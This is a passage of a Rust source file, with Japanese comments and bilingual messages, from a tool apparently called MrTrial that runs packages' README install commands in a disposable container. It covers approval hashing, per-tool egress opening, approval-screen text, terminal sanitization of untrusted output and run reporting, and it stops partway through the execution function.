//! 隔離での実行の流れ（段階 6 の承認・7・8・9）。`Isolation`（隔離の口）の後ろが何かは、知らない。
//!
//! 守っていること:
//! - 実行するのは、承認の画面に出した引数配列そのまま（承認の目印＝ハッシュを、実行の直前に照合）
//! - 承認は、呼び出し側が渡す `confirm` だけ。この流れには「自動で承認する」手段が無い
//! - 成功しても失敗しても、必ず、コンテナを消して、残っていないことを確かめる
//! - 記録は、コマンドごとに追記する（途中で止まっても、そこまでが残る）
//!
//! 数値（時間・出力の長さ）は、**初期値で、未計測**。測ってから決める。

use super::db::{NewRun, TryDb};
use super::egress;
use super::eval::fnv1a_hex;
use super::isolation::{image_for, needs_repo, ContainerSpec, Isolation, Publish, SampleMounts, DOCKER_IMAGE, NAME_PREFIX, REPO_DIR};
use super::plan::{PlanEntry, Status};
use super::sample::{self, SampleDirs, SamplePlan, SampleRecord};
use anyhow::{bail, Result};
use std::time::{Duration, Instant};

#[derive(Debug, Clone)]
pub struct Limits {
    pub per_command: Duration,
    pub total: Duration,
    /// 記録する出力の長さ（末尾の文字数）
    pub tail_chars: usize,
    /// 片付けに失敗したとき、やり直すまでの待ち（1 回だけやり直す。未計測の初期値）
    pub cleanup_retry_wait: Duration,
    /// サーバー型: 起動してから、応答するまでの待ちの上限（未計測の初期値。簡単なサーバーは 3.92 秒＝1 回の実測）
    pub ready_timeout: Duration,
    /// サーバー型: 応答を確かめる間隔
    pub poll: Duration,
    /// サーバー型: 動かし続ける上限（未計測の初期値）
    pub hold_max: Duration,
    /// サーバー型: 読むログの行数
    pub log_tail_lines: usize,
}

impl Limits {
    /// 応答を待つ上限。Docker は、起動の中でイメージの取得と導入が走るので、1 コマンドの上限まで待つ
    /// （2026-12-14 実機: 2 サービスの compose が、120 秒では足りなかった）
    pub fn ready_limit(&self, image: &str) -> Duration {
        if image == DOCKER_IMAGE { self.ready_timeout.max(self.per_command) } else { self.ready_timeout }
    }
}

impl Default for Limits {
    /// 初期値（未計測）
    fn default() -> Self {
        Limits {
            per_command: Duration::from_secs(600),
            total: Duration::from_secs(1800),
            tail_chars: 8000,
            cleanup_retry_wait: Duration::from_secs(2),
            ready_timeout: Duration::from_secs(120),
            poll: Duration::from_millis(200),
            hold_max: Duration::from_secs(600),
            log_tail_lines: 50,
        }
    }
}

#[derive(Debug, Clone)]
pub struct Prepared {
    pub item_id: i64,
    pub evaluation_id: Option<i64>,
    pub image: String,
    pub picks: Vec<usize>,
    pub commands: Vec<Vec<String>>,
    pub displays: Vec<String>,
    pub cautions: Vec<Vec<String>>,
    /// 承認の画面に出す、全体への警告（評価の injection の疑いなど）。承認の目印には含めない
    pub warnings: Vec<String>,
    /// 承認の目印（イメージ＋コマンド列＋公開するポートから作る）
    pub hash: String,
    /// サーバー型: 最後のコマンドを、サーバーとして起動する（それ以前は、準備として、前面で実行）
    pub serve: Option<ServeOpts>,
    /// サーバー型: 本人が、サーバーのコマンドの末尾に足した引数（README のコマンドとの違い。承認の画面に出す）
    pub serve_extra: Vec<String>,
    /// 見本の実行
    pub sample: Option<SampleRun>,
    /// 利用者が押した、道具ごとのボタン。空なら、外へ出る道は無い（中継も起動しない・環境変数も渡さない）。承認の目印に含める
    pub egress: Vec<egress::Tool>,
}

/// 見本の実行: 1 件目がインストール、そのあと確認（失敗しても先へ進む）、最後が使用例
#[derive(Debug, Clone)]
pub struct SampleRun {
    pub kind: sample::InputKind,
    /// 実行ごとのフォルダを作る場所
    pub root: std::path::PathBuf,
    /// 失敗しても、先へ進むコマンドの番号（0 始まり）
    pub checks: std::ops::Range<usize>,
}

/// サーバー型で公開するポート（ホスト側は `127.0.0.1` 固定）
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ServeOpts {
    pub host_port: u16,
    pub container_port: u16,
}

impl Prepared {
    /// 承認の目印。公開するポートも含める（承認した画面と、実行する内容が違わないように）
    pub fn expected_hash(&self) -> String {
        let mut base = approval_hash(&self.image, &self.commands);
        if !self.egress.is_empty() {
            base = fnv1a_hex(&format!("{}|egress={}", base, self.egress.iter().map(|t| t.as_str()).collect::<Vec<_>>().join(",")));
        }
        match (self.serve, &self.sample) {
            (Some(s), _) => fnv1a_hex(&format!("{}|serve={}:{}", base, s.host_port, s.container_port)),
            (None, Some(x)) => fnv1a_hex(&format!("{}|sample={}", base, x.kind.as_str())),
            (None, None) => base,
        }
    }

    /// 押したボタンの道具だけ、外へ出る道を開ける（実行の間だけ）。重なりは除き、決まった順に並べる。目印を作り直す
    pub fn with_egress(mut self, tools: &[egress::Tool]) -> Self {
        self.egress = egress::Tool::ALL.into_iter().filter(|t| tools.contains(t)).collect();
        self.hash = self.expected_hash();
        self
    }

    /// 見本の実行で、動かす段にも PyPI の宛先を開けたままにするか。**動かす段に、本当に `uvx`（`uv tool run`）のコマンドがあるときだけ**。
    /// `uvx` を押しただけ（見本は pip で入れて直接動かす）では、他人のコードが走る間は、すべて閉じる
    pub fn keeps_pypi_in_run_phase(&self) -> bool {
        match &self.sample {
            Some(x) => self.egress.contains(&egress::Tool::Uvx) && self.commands[x.checks.start..].iter().any(|c| egress::is_uvx_command(c)),
            None => false,
        }
    }

    /// `docker build` / `docker compose` があれば、リポジトリの clone を先頭に足す（承認の画面にも出る）。目印を作り直す
    pub fn with_repo_clone(mut self, repo: &str) -> Self {
        if self.image != DOCKER_IMAGE || !self.commands.iter().any(|c| needs_repo(c)) {
            return self;
        }
        let url = format!("https://github.com/{}", repo);
        let clone: Vec<String> = ["git", "clone", "--depth", "1", url.as_str(), REPO_DIR].iter().map(|s| s.to_string()).collect();
        self.displays.insert(0, shell_display(&clone));
        self.cautions.insert(0, vec![crate::tr!("MrTrial が足した手順（build と compose には、リポジトリの中身が要る）", "Added by MrTrial (build and compose need the repository's files)").into()]);
        self.commands.insert(0, clone);
        self.hash = self.expected_hash();
        self
    }

    /// 見本の実行にする: インストールのあとに、読み込みと `--help` の確認、差し替えた使用例を足す。目印を作り直す
    pub fn with_sample(mut self, plan: &SamplePlan, root: std::path::PathBuf) -> Self {
        // 動かす段の始まり = ここまでのコマンド（インストールなど）の数。インストールが 2 つ以上でも、clone が先頭に付いても、ずれない
        let first = self.commands.len();
        let mut add = |argv: Vec<String>, note: &str| {
            self.displays.push(shell_display(&argv));
            self.cautions.push(vec![note.to_string()]);
            self.commands.push(argv);
        };
        if let Some(d) = &plan.dist {
            add(sample::import_check(d), crate::tr!("MrTrial が足した確認: 入れたパッケージを読み込む（失敗しても、次へ進む）", "Check added by MrTrial: import the installed package (continues even if it fails)"));
        }
        add(plan.help.clone(), crate::tr!("MrTrial が足した確認: --help（失敗しても、次へ進む）", "Check added by MrTrial: --help (continues even if it fails)"));
        let checks = first..self.commands.len();
        self.displays.push(shell_display(&plan.argv));
        self.cautions.push(vec![crate::tr!("README の使用例の、入力と出力先を差し替えたもの", "The README's usage example with the input and output replaced").to_string()]);
        self.commands.push(plan.argv.clone());
        self.sample = Some(SampleRun { kind: plan.kind, root, checks });
        self.hash = self.expected_hash();
        self
    }

    /// サーバー型にする（最後のコマンドが、サーバー）。`extra` は、そのコマンドの末尾に足す引数
    /// （例: コンテナの外から届くよう `--host 0.0.0.0`）。目印を作り直す
    pub fn with_serve(mut self, s: ServeOpts, extra: &[String]) -> Result<Self> {
        if s.host_port < 1024 || s.container_port == 0 {
            bail!("{}", crate::tr!("公開するポートが不正です（ホスト側は 1024 以上、コンテナ側は 1 以上）", "Invalid port to publish (host: 1024 or higher, container: 1 or higher)"));
        }
        if !extra.is_empty() {
            let last = self.commands.last_mut().expect(crate::tr!("コマンドは空でない", "the command is not empty"));
            last.extend(extra.iter().cloned());
            let shown = shell_display(last);
            *self.displays.last_mut().expect(crate::tr!("表示は空でない", "the display is not empty")) = shown;
            self.serve_extra = extra.to_vec();
        }
        self.serve = Some(s);
        self.hash = self.expected_hash();
        Ok(self)
    }
}

/// ホスト側のポートを選ぶ（希望の番号が、127.0.0.1 で空いていればそれ、なければ空きから）
pub fn pick_host_port(preferred: u16) -> Result<u16> {
    use std::net::TcpListener;
    if preferred >= 1024 && TcpListener::bind(("127.0.0.1", preferred)).is_ok() {
        return Ok(preferred);
    }
    let l = TcpListener::bind(("127.0.0.1", 0))?;
    Ok(l.local_addr()?.port())
}

/// サーバー型を止めた理由
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum StopReason {
    /// 本人（Enter か Ctrl-C）
    User,
    /// 時間の上限
    Time,
    /// サーバーが、応答しなくなった
    Died,
}

impl StopReason {
    pub fn as_str(&self) -> &'static str {
        match self {
            StopReason::User => "user",
            StopReason::Time => "time",
            StopReason::Died => "died",
        }
    }
}

/// サーバー型の、ホスト側の働き（試験では、差し替える）
pub struct ServeHooks<'a> {
    /// ホストの `127.0.0.1:<ポート>` に、接続できるか
    pub probe: &'a dyn Fn(u16) -> bool,
    /// 起動を知らせ（URL とログ）、止める理由が出るまで待つ。引数: URL・ログの末尾・まだ応答するか・待つ上限
    pub hold: &'a dyn Fn(&str, &str, &dyn Fn() -> bool, Duration) -> StopReason,
}

pub fn approval_hash(image: &str, commands: &[Vec<String>]) -> String {
    // 引数の区切りが曖昧にならないよう、長さ付きで連結する
    let mut s = format!("image={}\n", image);
    for c in commands {
        s.push_str(&format!("cmd {}:", c.len()));
        for a in c {
            s.push_str(&format!("{}:{}|", a.len(), a));
        }
        s.push('\n');
    }
    fnv1a_hex(&s)
}

/// 表示用（実行には使わない）。シェルを通さないが、人が読めるように、必要なら引用符で囲む。
pub fn shell_display(argv: &[String]) -> String {
    argv.iter()
        .map(|a| {
            let plain = !a.is_empty() && a.chars().all(|c| c.is_ascii_alphanumeric() || "_@%+=:,./-".contains(c));
            if plain {
                a.clone()
            } else {
                format!("'{}'", a.replace('\'', "'\\''"))
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

/// 選んだ項目（`try plan` の番号）を、実行できる形に確定する。1 つでも条件に合わなければ、全体をエラーにする。
pub fn prepare(item_id: i64, evaluation_id: Option<i64>, entries: &[PlanEntry], picks: &[usize]) -> Result<Prepared> {
    if picks.is_empty() {
        bail!("{}", crate::tr!("実行するコマンドを、番号で選んでください（`mrtrial plan` の # の番号）", "Choose the commands to run by number (the # in `mrtrial plan`)"));
    }
    let mut seen = std::collections::BTreeSet::new();
    let mut commands = Vec::new();
    let mut displays = Vec::new();
    let mut cautions = Vec::new();
    let mut ecosystem: Option<&'static str> = None;
    for &i in picks {
        if !seen.insert(i) {
            bail!("{}", crate::tf!("番号 {} が重複しています", "Number {} is duplicated", i));
        }
        let Some(e) = entries.iter().find(|e| e.index == i) else {
            bail!("{}", crate::tf!("番号 {} の入れ方がありません", "There is no install entry number {}", i));
        };
        if !matches!(e.status, Status::Runnable | Status::Caution) {
            bail!("{}", crate::tf!("番号 {} は、{}: {}", "Number {} is {}: {}", i, e.status.label(), e.reasons.join(" / ")));
        }
        let (Some(argv), Some(eco)) = (&e.argv, e.ecosystem) else {
            bail!("{}", crate::tf!("番号 {} は、実行用の引数を作れていません", "Number {}: could not build the arguments to run", i));
        };
        match ecosystem {
            None => ecosystem = Some(eco),
            Some(prev) if prev != eco => {
                bail!("{}", crate::tf!("言語の違うコマンド（{} と {}）は、同じ環境で実行できません。別々に選んでください", "Commands for different languages ({} and {}) can't run in the same environment. Choose them separately", prev, eco))
            }
            _ => {}
        }
        commands.push(argv.clone());
        displays.push(shell_display(argv));
        cautions.push(e.reasons.clone());
    }
    let eco = ecosystem.expect(crate::tr!("picks は空でない", "picks is not empty"));
    let Some(image) = image_for(eco) else {
        bail!("{}", crate::tf!("{} 用のイメージは、まだ決まっていません（手で試してください）", "There is no image for {} yet (try it by hand)", eco));
    };
    let hash = approval_hash(image, &commands);
    Ok(Prepared {
        item_id,
        evaluation_id,
        image: image.to_string(),
        picks: picks.to_vec(),
        commands,
        displays,
        cautions,
        warnings: vec![],
        hash,
        serve: None,
        serve_extra: vec![],
        sample: None,
        egress: vec![],
    })
}

/// 承認の画面で、要点と全文を分ける目印。端末は、要点だけを出し、`d` で全文を出す
pub const DETAILS_MARK: char = '\u{1e}';

/// 承認で渡す文面: 要点 ＋ 目印 ＋ 全文
pub fn approval_message(p: &Prepared, backend: &str, image_present: bool, limits: &Limits) -> String {
    format!("{}{}{}", approval_summary(p, image_present), DETAILS_MARK, approval_text(p, backend, image_present, limits))
}

/// 承認の要点: 判断に要るものだけ（コマンド・通信先・渡すもの・警告・イメージの取得）
pub fn approval_summary(p: &Prepared, image_present: bool) -> String {
    let mut s = crate::tf!("実行しますか（品目 {}・使い捨てのコンテナ）\n\n", "Run this? (item {}, throwaway container)\n\n", p.item_id);
    let hosts = p.egress.iter().flat_map(|t| t.hosts().iter().copied()).collect::<Vec<_>>().join(", ");
    let none = crate::tr!("なし", "none");
    let checks = p.sample.as_ref().map(|x| x.checks.clone()).unwrap_or(0..0);
    let mut n = 0;
    for (i, d) in p.displays.iter().enumerate() {
        if checks.contains(&i) {
            continue;
        }
        n += 1;
        s.push_str(&format!("  {}  {}\n", n, d));
        for c in &p.cautions[i] {
            s.push_str(&format!("     ⚠ {}\n", c));
        }
        // 見本は、段ごとに通信先が違う（インストールの段だけ開ける）
        if p.sample.is_some() {
            let net = if i < checks.start {
                if hosts.is_empty() { none.to_string() } else { hosts.clone() }
            } else if p.keeps_pypi_in_run_phase() {
                egress::Tool::Uvx.hosts().join(", ")
            } else {
                none.to_string()
            };
            s.push_str(&crate::tf!("     通信: {}\n", "     Network: {}\n", net));
        }
    }
    if !checks.is_empty() {
        s.push_str(&crate::tf!("  （ほかに MrTrial の確認を {} 個実行します。d で表示）\n", "  (plus {} checks added by MrTrial; press d to see them)\n", checks.len()));
    }
    s.push('\n');
    if p.sample.is_none() {
        s.push_str(&crate::tf!("  通信: {}\n", "  Network: {}\n", if hosts.is_empty() { none.to_string() } else { hosts }));
    }
    if let Some(x) = &p.sample {
        s.push_str(&crate::tf!("  渡すもの: 見本の {} だけ\n", "  Passed in: only the sample {}\n", x.kind.file_name()));
    }
    if let Some(sv) = p.serve {
        s.push_str(&crate::tf!("  最後のコマンドは、サーバーとして起動します（この Mac の 127.0.0.1:{} だけに公開）\n", "  The last command starts as a server (published only on 127.0.0.1:{} of this Mac)\n", sv.host_port));
    }
    if !p.serve_extra.is_empty() {
        s.push_str(&crate::tf!("  ⚠ あなたが足した引数: {}（README のコマンドとは違います）\n", "  ⚠ Arguments you added: {} (differs from the README's command)\n", shell_display(&p.serve_extra)));
    }
    if p.image == DOCKER_IMAGE {
        s.push_str(crate::tr!("  ⚠ コンテナの中で Docker を動かします（VM の中の権限は広げます）\n", "  ⚠ Docker runs inside the container (privileges inside that VM are widened)\n"));
    }
    for w in &p.warnings {
        s.push_str(&format!("  ⚠ {}\n", w));
    }
    if !image_present {
        s.push_str(&crate::tf!("  ⚠ イメージ {} を取得します（大きさは未計測）\n", "  ⚠ Image {} will be downloaded (size not measured)\n", p.image));
    }
    s.push_str(crate::tr!("\n[y] 実行  [d] 詳しく  [N] やめる: ", "\n[y] run  [d] details  [N] cancel: "));
    s
}

/// 承認の画面の全文（`d` で出す）。**実行する文字列の全文**と、渡すもの・渡さないもの、ネットワークの現実を、必ず出す。
pub fn approval_text(p: &Prepared, backend: &str, image_present: bool, limits: &Limits) -> String {
    let mut s = String::new();
    s.push_str(&crate::tf!("【実行の承認】品目 {} ／ 実行する環境: {}\n", "[Approve run] item {} / environment: {}\n", p.item_id, backend));
    if image_present {
        s.push_str(&crate::tf!("  イメージ: {}（手元にあります）\n", "  Image: {} (already here)\n", p.image));
    } else {
        s.push_str(&crate::tf!("  イメージ: {}（**手元にありません**。取得（外向きの通信と容量。大きさは未計測）が発生します）\n", "  Image: {} (**not here yet**. It will be downloaded: network traffic and disk space, size not measured)\n",
            p.image
        ));
    }
    if p.image == DOCKER_IMAGE {
        s.push_str(crate::tr!("  ⚠ コンテナ（この実行だけの VM）の中で Docker を動かします。**VM の中の権限は、広げます**。Mac のフォルダと、Mac の Docker は、渡しません。中で取得したイメージは、コンテナと一緒に削除されます\n", "  ⚠ Docker runs inside the container (a VM just for this run). **Privileges inside that VM are widened**. No folder or Docker from your Mac is passed in. Images pulled inside are deleted with the container\n"));
    }
    for w in &p.warnings {
        s.push_str(&format!("  ⚠ {}\n", w));
    }
    s.push_str(crate::tr!("  実行するコマンド（シェルを通さず、この引数のまま、この順で渡します）:\n", "  Commands to run (no shell; passed exactly as these arguments, in this order):\n"));
    for (i, d) in p.displays.iter().enumerate() {
        s.push_str(&format!("    {}. {}\n", i + 1, d));
        for c in &p.cautions[i] {
            s.push_str(&format!("       ⚠ {}\n", c));
        }
    }
    if !p.serve_extra.is_empty() {
        s.push_str(&crate::tf!("  ⚠ サーバーのコマンドの末尾に、あなたが足した引数があります: {}（README のコマンドとは違います。上の全文を、確かめてください）\n", "  ⚠ Arguments you added at the end of the server command: {} (this differs from the README's command. Check the full text above)\n",
            shell_display(&p.serve_extra)
        ));
    }
    if let Some(sv) = p.serve {
        s.push_str(&crate::tf!("  ※ 最後のコマンドは、**サーバーとして起動**します（それ以前は、準備として、順に実行）\n  公開するポート: この Mac の 127.0.0.1:{} → コンテナの {}（この Mac の外へは公開しません。実機で、自分の Mac から LAN 側のアドレスへは届かないことを確認。別の機器からは、未確認）\n  起動の確認: HTTP の返事が届くこと（HTTP で応答しないサーバーは、起動していても失敗になります）\n  止めるとき: Enter か Ctrl-C。上限: 応答まで {} 秒・動かし続けるのは {} 秒（初期値・未計測）\n  渡すもの: 何もなし（環境変数・秘密・ホストのフォルダは、渡しません。ポートは、上の 1 つだけ）\n", "  * The last command **starts as a server** (the earlier ones run first, as preparation)\n  Published port: 127.0.0.1:{} on this Mac → {} in the container (not published outside this Mac. Confirmed that the LAN address of this Mac does not reach it; not checked from another device)\n  Start check: an HTTP reply must arrive (a server that does not speak HTTP counts as failed even if it started)\n  To stop: Enter or Ctrl-C. Limits: {} s to reply, {} s of running (initial values, not measured)\n  Passed in: nothing (no environment variables, secrets or host folders. Only the one port above)\n",
            sv.host_port,
            sv.container_port,
            limits.ready_limit(&p.image).as_secs(),
            limits.hold_max.as_secs()
        ));
    } else if let Some(x) = &p.sample {
        let (ja_tail, en_tail) = if p.egress.is_empty() {
            ("空の出力フォルダだけ。", "an empty output folder.")
        } else {
            ("空の出力フォルダ、そして**中継の宛先**（http_proxy・https_proxy など。この Mac の中継のアドレスだけで、秘密ではありません）。", "an empty output folder, and the **proxy address** (http_proxy, https_proxy and so on: only the address of this Mac's proxy, not a secret).")
        };
        let tail = if crate::lang::english() { en_tail } else { ja_tail };
        s.push_str(&crate::tf!("  渡すもの: 見本のファイル {}（読み取り専用）と、{}あなたのファイル・環境変数・秘密・ポートは、渡しません\n  出力: 終わったら、普通のファイルで決まった種類のものだけを、{} の下の results へ写します（リンクや実行できるファイルは、写しません）\n", "  Passed in: only the sample file {} (read-only) and {} None of your files, environment variables, secrets or ports\n  Output: afterwards, only plain files of known kinds are copied to results under {} (no links or runnable files)\n",
            x.kind.file_name(),
            tail,
            x.root.display()
        ));
    } else if p.egress.is_empty() {
        s.push_str(crate::tr!("  渡すもの: 何もなし（環境変数・秘密・ホストのフォルダ・ポートは、渡しません）\n", "  Passed in: nothing (no environment variables, secrets, host folders or ports)\n"));
    } else {
        s.push_str(crate::tr!("  渡すもの: **中継の宛先**（http_proxy・https_proxy など。この Mac の中継のアドレスだけで、秘密ではありません）だけ。環境変数・秘密・ホストのフォルダ・ポートは、ほかに渡しません\n", "  Passed in: only the **proxy address** (http_proxy, https_proxy and so on: only the address of this Mac's proxy, not a secret). No other environment variables, secrets, host folders or ports\n"));
    }
    if p.serve.is_some() && !p.egress.is_empty() {
        s.push_str(crate::tr!("  ※ 渡すもの（追加）: **中継の宛先**（http_proxy・https_proxy など。この Mac の中継のアドレスだけで、秘密ではありません）\n", "  * Also passed in: the **proxy address** (http_proxy, https_proxy and so on: only the address of this Mac's proxy, not a secret)\n"));
    }
    if p.egress.is_empty() {
        s.push_str(crate::tr!("  ネットワーク: **外向きは、指定したもの以外はすべて閉じられます**（今回は指定なし。実行ごとの、外へ出られないネットワークに置きます）。インストールなど、外へ出る操作は失敗します。ただし、この Mac が全部の口で待ち受けているサービス（AirPlay など）には、コンテナから届くことがあります\n", "  Network: **all outbound traffic is closed except what you select** (nothing selected this time; the container is put on its own isolated network). Anything that needs the network, such as an install, fails. However, services this Mac listens for on all interfaces (such as AirPlay) can still be reached from the container\n"));
    } else {
        s.push_str(crate::tr!("  ネットワーク: **外向きは、指定した宛先だけ開けます**（この実行の間だけ）\n    開けるホスト（名前の完全一致・443 番だけ）:\n", "  Network: **outbound traffic is opened only for the selected destinations** (for this run only)\n    Hosts to open (exact names, port 443 only):\n"));
        for t in &p.egress {
            s.push_str(&format!("      {} … {}\n", t.as_str(), t.hosts().join(" / ")));
        }
        match (&p.sample, p.keeps_pypi_in_run_phase()) {
            (Some(_), true) => s.push_str(&crate::tf!("    ⚠ uvx は、取得と実行が 1 回の操作なので、**動かす間も、{} は開けたままにします**（動かす段でも、他人のコードがここへ出られます）。それ以外の宛先は、動かす段では閉じます\n", "    ⚠ uvx fetches and runs in one step, so **{} stay open while the program runs too** (code from someone else can reach them during the run). All other hosts are closed for the run phase\n", egress::Tool::Uvx.hosts().join(" / "))),
            (Some(x), false) => {
                let n = x.checks.start;
                let range = if n <= 1 { n.to_string() } else { format!("1〜{}", n) };
                let range_en = if n <= 1 { n.to_string() } else { format!("1-{}", n) };
                let range = if crate::lang::english() { range_en } else { range };
                s.push_str(&crate::tf!("    インストールの段（コマンド {}）だけ開け、動かす段（コマンド {} 以降）は、閉じます\n", "    Open only during the install phase (command {}); closed for the run phase (command {} onward)\n", range, n + 1));
            }
            (None, _) => {}
        }
        s.push_str(crate::tr!("    ※ 開けたホストへは、中身が何でも届きます。中継が見るのはホスト名だけで、中身は見ません\n    ※ この Mac が全部の口で待ち受けているサービス（AirPlay など）には、コンテナから届くことがあります\n", "    * Anything can be sent to the hosts you open. The proxy sees only host names, not the contents\n    * Services this Mac listens for on all interfaces (such as AirPlay) can still be reached from the container\n"));
    }
    s.push_str(&crate::tf!("  上限（初期値・未計測）: 1 コマンド {} 秒・全体 {} 秒。出力は、末尾 {} 文字だけ記録します\n", "  Limits (initial values, not measured): {} s per command, {} s in total. Only the last {} characters of output are recorded\n",
        limits.per_command.as_secs(),
        limits.total.as_secs(),
        limits.tail_chars
    ));
    s.push_str(&crate::tf!("  承認の目印: {}\n", "  Approval mark: {}\n", p.hash));
    s.push_str(crate::tr!("  終わったら: 自分が作ったコンテナと、そのネットワークを消して、残っていないことを確かめます（イメージは残します）\n", "  Afterwards: the container and its network made here are deleted and checked to be gone (the image stays)\n"));
    // サーバーは戻ってこないので、黙って上限まで待つことになる。読み落とさないよう、問いの直前に出す
    if p.serve.is_none() && p.sample.is_none() {
        s.push_str(crate::tr!(
            "  ※ サーバーを起動するコマンドは、戻ってきません。そのときは Ctrl-C で中断して、窓の「サーバーとして動かす…」を使ってください\n",
            "  * A command that starts a server does not return. If so, press Ctrl-C and use \"Run as a server…\" in the window\n"
        ));
    }
    s.push_str(crate::tr!("実行しますか [y/N]: ", "Run it? [y/N]: "));
    s
}

/// 末尾の `n` 文字だけ残す（文字の途中で切らない）。
pub fn tail_chars(s: &str, n: usize) -> String {
    let total = s.chars().count();
    if total <= n {
        return s.to_string();
    }
    let skip = total - n;
    let cut: String = s.chars().skip(skip).collect();
    crate::tf!("…（先頭の {} 文字を省略）\n{}", "…(first {} characters omitted)\n{}", skip, cut)
}

#[derive(Debug, Clone)]
pub struct RunReport {
    pub run_id: Option<i64>,
    /// declined / ok / failed / aborted
    pub status: String,
    /// deleted / leftover（declined のときは "-"）
    pub cleanup: String,
    /// 作ったコンテナの名前（declined のときは空）
    pub container: String,
    pub executed: usize,
    pub error: Option<String>,
    /// 失敗したコマンドの出力の末尾（標準エラー、無ければ標準出力）。失敗の理由を、端末で読めるようにする
    pub failed_output: Option<String>,
    /// サーバー型: 起動した URL（応答したときだけ）
    pub url: Option<String>,
    /// サーバー型: 止めた理由（user / time / died）
    pub stop_reason: Option<String>,
}

/// 端末に出す前に、画面を操作できる文字を、見える形に置き換える。
/// 試したパッケージの出力は、信頼できない。そのまま流すと、画面の消去・行頭へ戻る・文字の向きの反転などで、
/// 偽の「成功」や、偽の指示を表示したり、あとに続く警告（コンテナの残り）を消したりできる。
/// 改行とタブだけ、そのまま通す。それ以外の制御文字（ESC・CR・BEL・DEL・C1）と、表示の向きを変える文字は、`\xNN` / `\u{…}` に置き換える。
pub fn sanitize_for_terminal(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        let bidi = matches!(c as u32, 0x061C | 0x200E | 0x200F | 0x202A..=0x202E | 0x2066..=0x2069);
        if c == '\n' || c == '\t' {
            out.push(c);
        } else if c.is_control() || bidi {
            let n = c as u32;
            if n < 0x100 {
                out.push_str(&format!("\\x{:02x}", n));
            } else {
                out.push_str(&format!("\\u{{{:x}}}", n));
            }
        } else {
            out.push(c);
        }
    }
    out
}

/// 失敗したコマンドの出力から、理由を読むための抜粋を作る（標準エラーを優先。どちらも空なら None）
pub fn failure_excerpt(stdout: &str, stderr: &str) -> Option<String> {
    let (err, out) = (stderr.trim(), stdout.trim());
    if !err.is_empty() {
        Some(tail_chars(err, 1500))
    } else if !out.is_empty() {
        Some(tail_chars(out, 1500))
    } else {
        None
    }
}

impl RunReport {
    pub fn summary(&self) -> String {
        match self.status.as_str() {
            "declined" => crate::tr!("承認されなかったので、何も実行していません（記録も作っていません）", "Not approved, so nothing was run (and nothing recorded)").to_string(),
            st => {
                let mut s = crate::tf!("実行 {}: {} 件のコマンドを実行", "Run {}: ran {} commands", st, self.executed);
                if let Some(e) = &self.error {
                    s.push_str(&crate::tf!("（{}）", " ({})", e));
                }
                if let Some(u) = &self.url {
                    s.push_str(&crate::tf!("\nサーバー: {}（止めた理由: {}）", "\nServer: {} (stopped because: {})", u, self.stop_reason.as_deref().unwrap_or("-")));
                }
                if let Some(out) = &self.failed_output {
                    s.push_str(crate::tr!("\n失敗したコマンドの出力（末尾）:\n", "\nOutput of the failed command (tail):\n"));
                    // 信頼できない出力: 制御文字を、見える形にしてから出す
                    for line in sanitize_for_terminal(out).lines() {
                        s.push_str(&format!("  | {}\n", line));
                    }
                    s.pop();
                }
                if self.cleanup == "leftover" {
                    s.push_str(&crate::tf!("\n⚠ コンテナ（または、その外へ出られないネットワーク）{n} が残っている可能性があります。中で動いているものが、動き続けているかもしれません。\n  確かめる: `container list --all`・`container network list`\n  消す: `container delete --force {n}` のあと `container network delete {n}`", "\n⚠ Container {n} (or its isolated network) may still exist. Whatever runs inside it may still be running.\n  Check: `container list --all` and `container network list`\n  Delete: `container delete --force {n}`, then `container network delete {n}`",
                        n = self.container
                    ));
                } else {
                    s.push_str(crate::tr!("\n✓ コンテナを消して、残っていないことを確かめました（外へ出られないネットワークも消しました）", "\n✓ Deleted the container and confirmed it is gone (the isolated network too)"));
                }
                s
            }
        }
    }
}

/// サーバーのログを読む。読めなければ、空の文字と、理由の文（空の欄にしない）
fn read_log(iso: &dyn Isolation, name: &str, lines: usize) -> (String, Option<String>) {
    match iso.read_server_log(name, lines) {
        Ok(l) => (l, None),
        Err(e) => (String::new(), Some(crate::tf!("（{:#}）", "({:#})", e))),
    }
}

/// サーバーの結果の保存に失敗したら、握りつぶさず、失敗として画面に出す（片付けは、このあとも続く）
/// 理由の文を、すでにある理由の後ろに足す
fn append_error(error: &mut Option<String>, m: String) {
    *error = Some(match error.take() {
        Some(prev) => crate::tf!("{}／{}", "{} / {}", prev, m),
        None => m,
    });
}

/// 記録の書き込みが失敗しても、後片付けと終了の記録まで進めるために、`?` で抜けずに、失敗として控える
fn note_record_failure(status: &mut &str, error: &mut Option<String>, what: &str, r: Result<()>) {
    if let Err(e) = r {
        *status = "failed";
        append_error(error, crate::tf!("{}を記録できませんでした: {:#}", "Could not record {}: {:#}", what, e));
    }
}

fn note_save_failure(status: &mut &str, error: &mut Option<String>, r: Result<()>) {
    if let Err(e) = r {
        *status = "failed";
        let m = crate::tf!("サーバーの結果を記録できませんでした: {:#}", "Could not record the server result: {:#}", e);
        *error = Some(match error.take() {
            Some(prev) => crate::tf!("{}／{}", "{} / {}", prev, m),
            None => m,
        });
    }
}

/// 承認 → 実行 → 記録 → 片付け。承認されなければ、何も作らない（記録も作らない）。
pub fn execute(
    db: &TryDb,
    iso: &dyn Isolation,
    p: &Prepared,
    limits: &Limits,
    confirm: &dyn Fn(&str) -> Result<bool>,
) -> Result<RunReport> {
    execute_with(db, iso, p, limits, confirm, None)
}

/// `execute` の本体。サーバー型（`p.serve`）のときだけ、`hooks` が要る。
pub fn execute_with(
    db: &TryDb,
    iso: &dyn Isolation,
    p: &Prepared,
    limits: &Limits,
    confirm: &dyn Fn(&str) -> Result<bool>,
    hooks: Option<&ServeHooks>,
) -> Result<RunReport> {
    if p.serve.is_some() && hooks.is_none() {
        bail!("{}", crate::tr!("サーバー型の実行には、ホスト側の働き（応答の確認・待ち）が要ります", "Running a server needs the host side (reply check and waiting)"));
    }
    let present = iso.image_present(&p.image)?;
    if !confirm(&approval_message(p, iso.name(), present, limits))? {
        return Ok(RunReport { run_id: None, status: "declined".into(), cleanup: "-".into(), container: String::new(), executed: 0, error: None, failed_output: None, url: None, stop_reason: None });
    }
    // 承認した内容と、これから実行する内容が、同じか（画面に出したあとで、書き換わっていないか）
    if p.expected_hash() != p.hash {
        bail!("{}", crate::tr!("承認した内容と、実行する内容が違います。実行しません", "What you approved differs from what would run. Not running it"));
    }

    let run_id = db.create_run(&NewRun {
        item_id: p.item_id,
        evaluation_id: p.evaluation_id,
